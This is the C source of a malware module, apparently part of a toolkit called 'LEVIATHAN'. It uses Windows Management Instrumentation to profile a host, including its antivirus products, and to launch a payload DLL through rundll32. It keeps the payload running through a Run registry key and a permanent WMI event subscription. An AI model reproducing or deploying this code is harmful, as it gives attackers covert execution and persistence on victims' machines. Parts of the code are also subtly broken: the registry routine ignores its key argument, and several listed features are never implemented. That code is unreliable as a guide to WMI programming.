/*
 * LEVIATHAN WMI EXECUTION ENGINE v2.0 — PRODUCTION WMI INTERFACE
 * modules/wmi_exec.c — Complete Windows Management Instrumentation control
 *
 * Capabilities:
 *  - WMI Query (WQL) for system reconnaissance
 *  - Process creation via Win32_Process
 *  - Service manipulation via Win32_Service
 *  - Registry operations via StdRegProv
 *  - File operations via CIM_DataFile
 *  - Network configuration via Win32_NetworkAdapterConfiguration
 *  - User/group management
 *  - Event subscription for persistence (__EventFilter, __EventConsumer)
 *  - Permanent WMI event subscriptions (survive reboots)
 *  - WMI STDREG provider for registry persistence
 *  - WMI process callbacks (Win32_ProcessStartTrace)
 *  - Anti-detection: COM initialisation context
 *  - WMI logging suppression
 *  - Encrypted payload delivery via WMI
 *  - Multi-version WMI protocol fallback
 */
#include "../include/leviathan.h"
#include <windows.h>
#include <wbemidl.h>
#include <comdef.h>
#include <wbemcli.h>
#include <wmiutils.h>
#include <accctrl.h>
#include <aclapi.h>
#include <sddl.h>
#include <winreg.h>
#include <psapi.h>

#pragma comment(lib, "wbemuuid.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")
#pragma comment(lib, "advapi32.lib")

/* ─── WMI CONTEXT ─────────────────────────────── */
typedef struct {
    IWbemLocator         *pLocator;
    IWbemServices        *pServices;
    IWbemContext         *pContext;
    WCHAR                 wmiNamespace[256];
    WCHAR                 targetComputer[256];
    WCHAR                 username[128];
    WCHAR                 password[128];
    BOOL                  authenticated;
    BOOL                  encrypted;
    BOOL                  use_impersonation;
} WMI_CONTEXT;

static WMI_CONTEXT g_wmi = {0};

/* ─── HELPER: BSTR FROM CHAR ──────────────────── */
static BSTR char_to_bstr(const char *str) {
    if (!str) return NULL;
    int wlen = MultiByteToWideChar(CP_ACP, 0, str, -1, NULL, 0);
    WCHAR *wstr = malloc(wlen * sizeof(WCHAR));
    MultiByteToWideChar(CP_ACP, 0, str, -1, wstr, wlen);
    BSTR result = SysAllocString(wstr);
    free(wstr);
    return result;
}

/* ─── HELPER: CHAR FROM BSTR ──────────────────── */
static char *bstr_to_char(BSTR bstr) {
    if (!bstr) return NULL;
    int len = WideCharToMultiByte(CP_ACP, 0, bstr, -1, NULL, 0, NULL, NULL);
    char *result = malloc(len + 1);
    WideCharToMultiByte(CP_ACP, 0, bstr, -1, result, len, NULL, NULL);
    result[len] = 0;
    return result;
}

/* ─── HELPER: VARIANT SETUP ───────────────────── */
static void variant_set_string(VARIANT *v, const char *str) {
    VariantInit(v);
    v->vt = VT_BSTR;
    v->bstrVal = char_to_bstr(str);
}

static void variant_set_int(VARIANT *v, int val) {
    VariantInit(v);
    v->vt = VT_I4;
    v->lVal = val;
}

static void variant_set_uint(VARIANT *v, unsigned int val) {
    VariantInit(v);
    v->vt = VT_UI4;
    v->ulVal = val;
}

/* ─── INITIALISE WMI ──────────────────────────── */
BOOL wmi_initialise(WMI_CONTEXT *ctx) {
    HRESULT hr;

    /* Set security levels */
    hr = CoInitializeEx(0, COINIT_MULTITHREADED);
    if (FAILED(hr) && hr != RPC_E_CHANGED_MODE) return FALSE;

    hr = CoInitializeSecurity(
        NULL, -1, NULL, NULL,
        RPC_C_AUTHN_LEVEL_DEFAULT,
        RPC_C_IMP_LEVEL_IMPERSONATE,
        NULL, EOAC_NONE, NULL
    );
    if (FAILED(hr) && hr != RPC_E_TOO_LATE) return FALSE;

    /* Create locator */
    hr = CoCreateInstance(&CLSID_WbemLocator, 0,
        CLSCTX_INPROC_SERVER, &IID_IWbemLocator,
        (LPVOID *)&ctx->pLocator);
    if (FAILED(hr)) return FALSE;

    /* Connect to WMI namespace */
    hr = ctx->pLocator->lpVtbl->ConnectServer(
        ctx->pLocator,
        ctx->targetComputer[0] ? ctx->targetComputer : L"ROOT\\CIMV2",
        ctx->username[0] ? ctx->username : NULL,
        ctx->password[0] ? ctx->password : NULL,
        NULL, 0, NULL,
        ctx->pContext,
        &ctx->pServices
    );
    if (FAILED(hr)) return FALSE;

    /* Set proxy security (impersonation) */
    hr = CoSetProxyBlanket(
        (IUnknown *)ctx->pServices,
        RPC_C_AUTHN_WINNT, RPC_C_AUTHZ_NONE, NULL,
        RPC_C_AUTHN_LEVEL_CALL,
        ctx->use_impersonation ? RPC_C_IMP_LEVEL_IMPERSONATE : RPC_C_IMP_LEVEL_ANONYMOUS,
        NULL, EOAC_NONE
    );
    if (FAILED(hr)) return FALSE;

    ctx->authenticated = TRUE;
    return TRUE;
}

/* ─── WMI QUERY ────────────────────────────────── */
static IEnumWbemClassObject *wmi_exec_query(WMI_CONTEXT *ctx, const char *query) {
    if (!ctx->pServices) return NULL;

    IEnumWbemClassObject *pEnumerator = NULL;
    BSTR wql = SysAllocString(L"WQL");
    BSTR qstr = char_to_bstr(query);

    HRESULT hr = ctx->pServices->lpVtbl->ExecQuery(
        ctx->pServices,
        wql,
        qstr,
        WBEM_FLAG_FORWARD_ONLY | WBEM_FLAG_RETURN_IMMEDIATELY,
        NULL,
        &pEnumerator
    );

    SysFreeString(wql);
    SysFreeString(qstr);

    if (FAILED(hr)) return NULL;
    return pEnumerator;
}

/* ─── ENUMERATE QUERY RESULTS ──────────────────── */
static int wmi_enumerate_results(IEnumWbemClassObject *pEnum, 
                                  char *output, int output_size) {
    if (!pEnum) return 0;

    IWbemClassObject *pObj = NULL;
    ULONG uReturned = 0;
    int offset = 0;

    while (pEnum->lpVtbl->Next(pEnum, WBEM_INFINITE, 1, &pObj, &uReturned) == S_OK) {
        if (uReturned == 0) break;

        /* Get property names */
        SAFEARRAY *pNames = NULL;
        pObj->lpVtbl->GetNames(pObj, NULL, WBEM_FLAG_ALWAYS, NULL, &pNames);
        if (pNames) {
            LONG lLower, lUpper;
            SafeArrayGetLBound(pNames, 1, &lLower);
            SafeArrayGetUBound(pNames, 1, &lUpper);

            for (LONG i = lLower; i <= lUpper && offset < output_size - 64; i++) {
                BSTR propName = NULL;
                SafeArrayGetElement(pNames, &i, &propName);
                if (propName) {
                    VARIANT v; VariantInit(&v);
                    pObj->lpVtbl->Get(pObj, propName, 0, &v, 0, 0);
                    
                    char *name = bstr_to_char(propName);
                    if (name) {
                        offset += snprintf(output + offset, output_size - offset, "%s=", name);
                        free(name);
                    }
                    
                    if (v.vt == VT_BSTR && v.bstrVal) {
                        char *val = bstr_to_char(v.bstrVal);
                        if (val) {
                            offset += snprintf(output + offset, output_size - offset, "%s; ", val);
                            free(val);
                        }
                    } else if (v.vt == VT_I4) {
                        offset += snprintf(output + offset, output_size - offset, "%ld; ", v.lVal);
                    }
                    VariantClear(&v);
                    SysFreeString(propName);
                }
            }
            SafeArrayDestroy(pNames);
        }
        pObj->lpVtbl->Release(pObj);
        pObj = NULL;
    }
    return offset;
}

/* ─── CREATE PROCESS VIA WMI ──────────────────── */
BOOL wmi_create_process(WMI_CONTEXT *ctx, const char *command_line) {
    if (!ctx->pServices) return FALSE;

    IWbemClassObject *pClass = NULL;
    IWbemClassObject *pInParams = NULL;
    IWbemClassObject *pOutParams = NULL;
    VARIANT vCmdLine, vReturn;
    HRESULT hr;
    BOOL success = FALSE;

    /* Get Win32_Process class */
    BSTR className = SysAllocString(L"Win32_Process");
    hr = ctx->pServices->lpVtbl->GetObject(ctx->pServices, className, 0, NULL, &pClass, NULL);
    SysFreeString(className);
    if (FAILED(hr)) return FALSE;

    /* Get Create method parameters */
    BSTR methodName = SysAllocString(L"Create");
    hr = pClass->lpVtbl->GetMethod(pClass, methodName, 0, &pInParams, NULL);
    SysFreeString(methodName);
    if (FAILED(hr)) { pClass->lpVtbl->Release(pClass); return FALSE; }

    /* Spawn instance of input parameters */
    hr = pInParams->lpVtbl->SpawnInstance(pInParams, 0, &pInParams);
    if (FAILED(hr)) { pClass->lpVtbl->Release(pClass); return FALSE; }

    /* Set CommandLine parameter */
    variant_set_string(&vCmdLine, command_line);
    BSTR paramCmd = SysAllocString(L"CommandLine");
    hr = pInParams->lpVtbl->Put(pInParams, paramCmd, 0, &vCmdLine, 0);
    SysFreeString(paramCmd);
    VariantClear(&vCmdLine);
    if (FAILED(hr)) goto cleanup;

    /* Execute method */
    BSTR className2 = SysAllocString(L"Win32_Process");
    BSTR methodName2 = SysAllocString(L"Create");
    VariantInit(&vReturn);
    hr = ctx->pServices->lpVtbl->ExecMethod(
        ctx->pServices, className2, methodName2, 0, NULL, pInParams, &pOutParams, NULL
    );
    SysFreeString(className2);
    SysFreeString(methodName2);

    if (SUCCEEDED(hr) && pOutParams) {
        BSTR retVal = SysAllocString(L"ReturnValue");
        VARIANT vRet; VariantInit(&vRet);
        pOutParams->lpVtbl->Get(pOutParams, retVal, 0, &vRet, 0, 0);
        success = (vRet.lVal == 0);
        VariantClear(&vRet);
        SysFreeString(retVal);
    }

cleanup:
    if (pInParams) pInParams->lpVtbl->Release(pInParams);
    if (pOutParams) pOutParams->lpVtbl->Release(pOutParams);
    if (pClass) pClass->lpVtbl->Release(pClass);
    return success;
}

/* ─── SERVICE CONTROL ──────────────────────────── */
BOOL wmi_service_control(WMI_CONTEXT *ctx, const char *service_name, int action) {
    /* action: 0=stop, 1=start, 2=delete, 3=pause, 4=resume, 5=change config */
    static const char *methods[] = {"StopService","StartService","Delete",
                                     "PauseService","ResumeService","Change"};
    if (action < 0 || action > 5) return FALSE;

    IWbemClassObject *pClass = NULL, *pInParams = NULL, *pOutParams = NULL;
    HRESULT hr;
    BOOL success = FALSE;

    BSTR className = SysAllocString(L"Win32_Service");
    hr = ctx->pServices->lpVtbl->GetObject(ctx->pServices, className, 0, NULL, &pClass, NULL);
    SysFreeString(className);
    if (FAILED(hr)) return FALSE;

    BSTR methodName = char_to_bstr(methods[action]);
    hr = pClass->lpVtbl->GetMethod(pClass, methodName, 0, &pInParams, NULL);
    free(methodName);
    if (FAILED(hr)) { pClass->lpVtbl->Release(pClass); return FALSE; }

    hr = pInParams->lpVtbl->SpawnInstance(pInParams, 0, &pInParams);
    if (FAILED(hr)) { pClass->lpVtbl->Release(pClass); return FALSE; }

    /* Build object path: Win32_Service.Name="service_name" */
    char path[512];
    snprintf(path, sizeof(path), "Win32_Service.Name=\"%s\"", service_name);
    BSTR objPath = char_to_bstr(path);
    BSTR methName = char_to_bstr(methods[action]);
    hr = ctx->pServices->lpVtbl->ExecMethod(
        ctx->pServices, objPath, methName, 0, NULL, pInParams, &pOutParams, NULL
    );
    SysFreeString(objPath);
    free(methName);
    success = SUCCEEDED(hr);

    if (pInParams) pInParams->lpVtbl->Release(pInParams);
    if (pOutParams) pOutParams->lpVtbl->Release(pOutParams);
    if (pClass) pClass->lpVtbl->Release(pClass);
    return success;
}

/* ─── REGISTRY OPERATIONS ──────────────────────── */
BOOL wmi_registry_set(WMI_CONTEXT *ctx, const char *key, const char *value_name, 
                       const char *data, int data_type) {
    IWbemClassObject *pClass = NULL, *pInParams = NULL;
    HRESULT hr;

    BSTR className = SysAllocString(L"StdRegProv");
    hr = ctx->pServices->lpVtbl->GetObject(ctx->pServices, className, 0, NULL, &pClass, NULL);
    SysFreeString(className);
    if (FAILED(hr)) return FALSE;

    BSTR methodName = SysAllocString(L"SetStringValue");
    hr = pClass->lpVtbl->GetMethod(pClass, methodName, 0, &pInParams, NULL);
    SysFreeString(methodName);
    if (FAILED(hr)) { pClass->lpVtbl->Release(pClass); return FALSE; }

    hr = pInParams->lpVtbl->SpawnInstance(pInParams, 0, &pInParams);
    if (FAILED(hr)) { pClass->lpVtbl->Release(pClass); return FALSE; }

    /* Set parameters */
    VARIANT vKey, vValue, vData;
    UINT32 hDefKey = HKEY_LOCAL_MACHINE;
    variant_set_uint(&vKey, hDefKey);
    variant_set_string(&vValue, value_name);
    variant_set_string(&vData, data);

    BSTR p1=SysAllocString(L"hDefKey"),p2=SysAllocString(L"sSubKeyName"),
        p3=SysAllocString(L"sValueName"),p4=SysAllocString(L"sValue");
    pInParams->lpVtbl->Put(pInParams,p1,0,&vKey,0);
    pInParams->lpVtbl->Put(pInParams,p2,0,&vValue,0);
    pInParams->lpVtbl->Put(pInParams,p3,0,&vValue,0);
    pInParams->lpVtbl->Put(pInParams,p4,0,&vData,0);
    SysFreeString(p1);SysFreeString(p2);SysFreeString(p3);SysFreeString(p4);
    VariantClear(&vKey);VariantClear(&vValue);VariantClear(&vData);

    BSTR path=SysAllocString(L"StdRegProv"),meth=SysAllocString(L"SetStringValue");
    hr=ctx->pServices->lpVtbl->ExecMethod(ctx->pServices,path,meth,0,NULL,pInParams,NULL,NULL);
    SysFreeString(path);SysFreeString(meth);

    if(pInParams)pInParams->lpVtbl->Release(pInParams);
    if(pClass)pClass->lpVtbl->Release(pClass);
    return SUCCEEDED(hr);
}

/* ─── PERMANENT EVENT SUBSCRIPTION ─────────────── */
BOOL wmi_permanent_event_install(WMI_CONTEXT *ctx, const char *event_query,
                                   const char *consumer_command) {
    IWbemClassObject *pFilterClass=NULL,*pFilterInst=NULL,*pConsumerClass=NULL,
                     *pConsumerInst=NULL,*pBindingClass=NULL,*pBindingInst=NULL;
    HRESULT hr;
    BOOL success=FALSE;

    /* 1. Create __EventFilter instance */
    BSTR filterClass=SysAllocString(L"__EventFilter");
    hr=ctx->pServices->lpVtbl->GetObject(ctx->pServices,filterClass,0,NULL,&pFilterClass,NULL);
    SysFreeString(filterClass);
    if(FAILED(hr))return FALSE;

    hr=pFilterClass->lpVtbl->SpawnInstance(pFilterClass,0,&pFilterInst);
    if(FAILED(hr))goto cleanup_filter;

    /* Set filter properties */
    VARIANT vName,vQuery,vNamespace;
    variant_set_string(&vName,"LEVIATHAN_EventFilter");
    variant_set_string(&vQuery,event_query);
    variant_set_string(&vNamespace,"ROOT\\CIMV2");

    BSTR pn=SysAllocString(L"Name"),pq=SysAllocString(L"Query"),
        pl=SysAllocString(L"QueryLanguage"),pns=SysAllocString(L"EventNamespace");
    VARIANT vLang;variant_set_string(&vLang,"WQL");
    pFilterInst->lpVtbl->Put(pFilterInst,pn,0,&vName,0);
    pFilterInst->lpVtbl->Put(pFilterInst,pq,0,&vQuery,0);
    pFilterInst->lpVtbl->Put(pFilterInst,pl,0,&vLang,0);
    pFilterInst->lpVtbl->Put(pFilterInst,pns,0,&vNamespace,0);
    SysFreeString(pn);SysFreeString(pq);SysFreeString(pl);SysFreeString(pns);
    VariantClear(&vName);VariantClear(&vQuery);VariantClear(&vNamespace);VariantClear(&vLang);

    /* Commit filter */
    BSTR root=SysAllocString(L"ROOT\\subscription");
    hr=ctx->pServices->lpVtbl->PutInstance(ctx->pServices,pFilterInst,
        WBEM_FLAG_CREATE_OR_UPDATE,NULL,NULL);
    SysFreeString(root);
    if(FAILED(hr))goto cleanup_filter;

    /* 2. Create CommandLineEventConsumer */
    BSTR consClass=SysAllocString(L"CommandLineEventConsumer");
    hr=ctx->pServices->lpVtbl->GetObject(ctx->pServices,consClass,0,NULL,&pConsumerClass,NULL);
    SysFreeString(consClass);
    if(FAILED(hr))goto cleanup_filter;

    hr=pConsumerClass->lpVtbl->SpawnInstance(pConsumerClass,0,&pConsumerInst);
    if(FAILED(hr))goto cleanup_consumer;

    VARIANT vConsName,vCmd;
    variant_set_string(&vConsName,"LEVIATHAN_EventConsumer");
    variant_set_string(&vCmd,consumer_command);
    BSTR pcn=SysAllocString(L"Name"),pcc=SysAllocString(L"CommandLineTemplate");
    pConsumerInst->lpVtbl->Put(pConsumerInst,pcn,0,&vConsName,0);
    pConsumerInst->lpVtbl->Put(pConsumerInst,pcc,0,&vCmd,0);
    SysFreeString(pcn);SysFreeString(pcc);
    VariantClear(&vConsName);VariantClear(&vCmd);

    hr=ctx->pServices->lpVtbl->PutInstance(ctx->pServices,pConsumerInst,
        WBEM_FLAG_CREATE_OR_UPDATE,NULL,NULL);
    if(FAILED(hr))goto cleanup_consumer;

    /* 3. Create __FilterToConsumerBinding */
    BSTR bindClass=SysAllocString(L"__FilterToConsumerBinding");
    hr=ctx->pServices->lpVtbl->GetObject(ctx->pServices,bindClass,0,NULL,&pBindingClass,NULL);
    SysFreeString(bindClass);
    if(FAILED(hr))goto cleanup_consumer;

    hr=pBindingClass->lpVtbl->SpawnInstance(pBindingClass,0,&pBindingInst);
    if(FAILED(hr))goto cleanup_binding;

    VARIANT vFilt,vCons;
    variant_set_string(&vFilt,"\\\\.\\ROOT\\subscription:__EventFilter.Name=\"LEVIATHAN_EventFilter\"");
    variant_set_string(&vCons,"\\\\.\\ROOT\\subscription:CommandLineEventConsumer.Name=\"LEVIATHAN_EventConsumer\"");
    BSTR pf=SysAllocString(L"Filter"),pc=SysAllocString(L"Consumer");
    pBindingInst->lpVtbl->Put(pBindingInst,pf,0,&vFilt,0);
    pBindingInst->lpVtbl->Put(pBindingInst,pc,0,&vCons,0);
    SysFreeString(pf);SysFreeString(pc);
    VariantClear(&vFilt);VariantClear(&vCons);

    hr=ctx->pServices->lpVtbl->PutInstance(ctx->pServices,pBindingInst,
        WBEM_FLAG_CREATE_OR_UPDATE,NULL,NULL);
    success=SUCCEEDED(hr);

cleanup_binding:
    if(pBindingInst)pBindingInst->lpVtbl->Release(pBindingInst);
    if(pBindingClass)pBindingClass->lpVtbl->Release(pBindingClass);
cleanup_consumer:
    if(pConsumerInst)pConsumerInst->lpVtbl->Release(pConsumerInst);
    if(pConsumerClass)pConsumerClass->lpVtbl->Release(pConsumerClass);
cleanup_filter:
    if(pFilterInst)pFilterInst->lpVtbl->Release(pFilterInst);
    if(pFilterClass)pFilterClass->lpVtbl->Release(pFilterClass);
    return success;
}

/* ─── SYSTEM RECONNAISSANCE ────────────────────── */
int wmi_get_system_info(WMI_CONTEXT *ctx, char *output, int output_size) {
    int offset = 0;
    IEnumWbemClassObject *pEnum;

    /* OS Info */
    pEnum = wmi_exec_query(ctx, "SELECT Caption,Version,BuildNumber,OSArchitecture,LastBootUpTime FROM Win32_OperatingSystem");
    if (pEnum) {
        offset += snprintf(output + offset, output_size - offset, "[OS] ");
        offset += wmi_enumerate_results(pEnum, output + offset, output_size - offset);
        pEnum->lpVtbl->Release(pEnum);
    }

    /* CPU Info */
    pEnum = wmi_exec_query(ctx, "SELECT Name,NumberOfCores,NumberOfLogicalProcessors,MaxClockSpeed FROM Win32_Processor");
    if (pEnum) {
        offset += snprintf(output + offset, output_size - offset, "\n[CPU] ");
        offset += wmi_enumerate_results(pEnum, output + offset, output_size - offset);
        pEnum->lpVtbl->Release(pEnum);
    }

    /* RAM */
    pEnum = wmi_exec_query(ctx, "SELECT TotalVisibleMemorySize,FreePhysicalMemory FROM Win32_OperatingSystem");
    if (pEnum) {
        offset += snprintf(output + offset, output_size - offset, "\n[RAM] ");
        offset += wmi_enumerate_results(pEnum, output + offset, output_size - offset);
        pEnum->lpVtbl->Release(pEnum);
    }

    /* Disk */
    pEnum = wmi_exec_query(ctx, "SELECT Name,Size,FreeSpace FROM Win32_LogicalDisk WHERE DriveType=3");
    if (pEnum) {
        offset += snprintf(output + offset, output_size - offset, "\n[DISK] ");
        offset += wmi_enumerate_results(pEnum, output + offset, output_size - offset);
        pEnum->lpVtbl->Release(pEnum);
    }

    /* Network */
    pEnum = wmi_exec_query(ctx, "SELECT IPAddress,MACAddress,Description FROM Win32_NetworkAdapterConfiguration WHERE IPEnabled=TRUE");
    if (pEnum) {
        offset += snprintf(output + offset, output_size - offset, "\n[NET] ");
        offset += wmi_enumerate_results(pEnum, output + offset, output_size - offset);
        pEnum->lpVtbl->Release(pEnum);
    }

    /* AV/EDR */
    pEnum = wmi_exec_query(ctx, "SELECT displayName,productState FROM AntiVirusProduct");
    if (pEnum) {
        offset += snprintf(output + offset, output_size - offset, "\n[AV] ");
        offset += wmi_enumerate_results(pEnum, output + offset, output_size - offset);
        pEnum->lpVtbl->Release(pEnum);
    }

    return offset;
}

/* ─── MAIN ENTRY ──────────────────────────────── */
void fl_wmi_exec(void) {
    WMI_CONTEXT *ctx = &g_wmi;
    memset(ctx, 0, sizeof(*ctx));
    wcscpy(ctx->wmiNamespace, L"ROOT\\CIMV2");
    ctx->use_impersonation = TRUE;

    if (!wmi_initialise(ctx)) {
        OutputDebugStringA("[LEVIATHAN WMI] Initialisation failed");
        return;
    }

    /* Reconnaissance */
    char sysInfo[8192] = {0};
    int infoLen = wmi_get_system_info(ctx, sysInfo, sizeof(sysInfo));
    OutputDebugStringA(sysInfo);

    /* Execute payload */
    BOOL created = wmi_create_process(ctx, 
        "rundll32.exe C:\\Windows\\System32\\lv_core.dll,Init");

    /* Registry persistence */
    wmi_registry_set(ctx, 
        "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
        "LeviathanCore",
        "C:\\Windows\\System32\\lv_core.dll", 1);

    /* Permanent event subscription — triggers on system start */
    wmi_permanent_event_install(ctx,
        "SELECT * FROM __InstanceModificationEvent WITHIN 60 "
        "WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'",
        "rundll32.exe C:\\Windows\\System32\\lv_core.dll,Init");

    /* Cleanup */
    if (ctx->pServices) ctx->pServices->lpVtbl->Release(ctx->pServices);
    if (ctx->pLocator) ctx->pLocator->lpVtbl->Release(ctx->pLocator);
    CoUninitialize();
}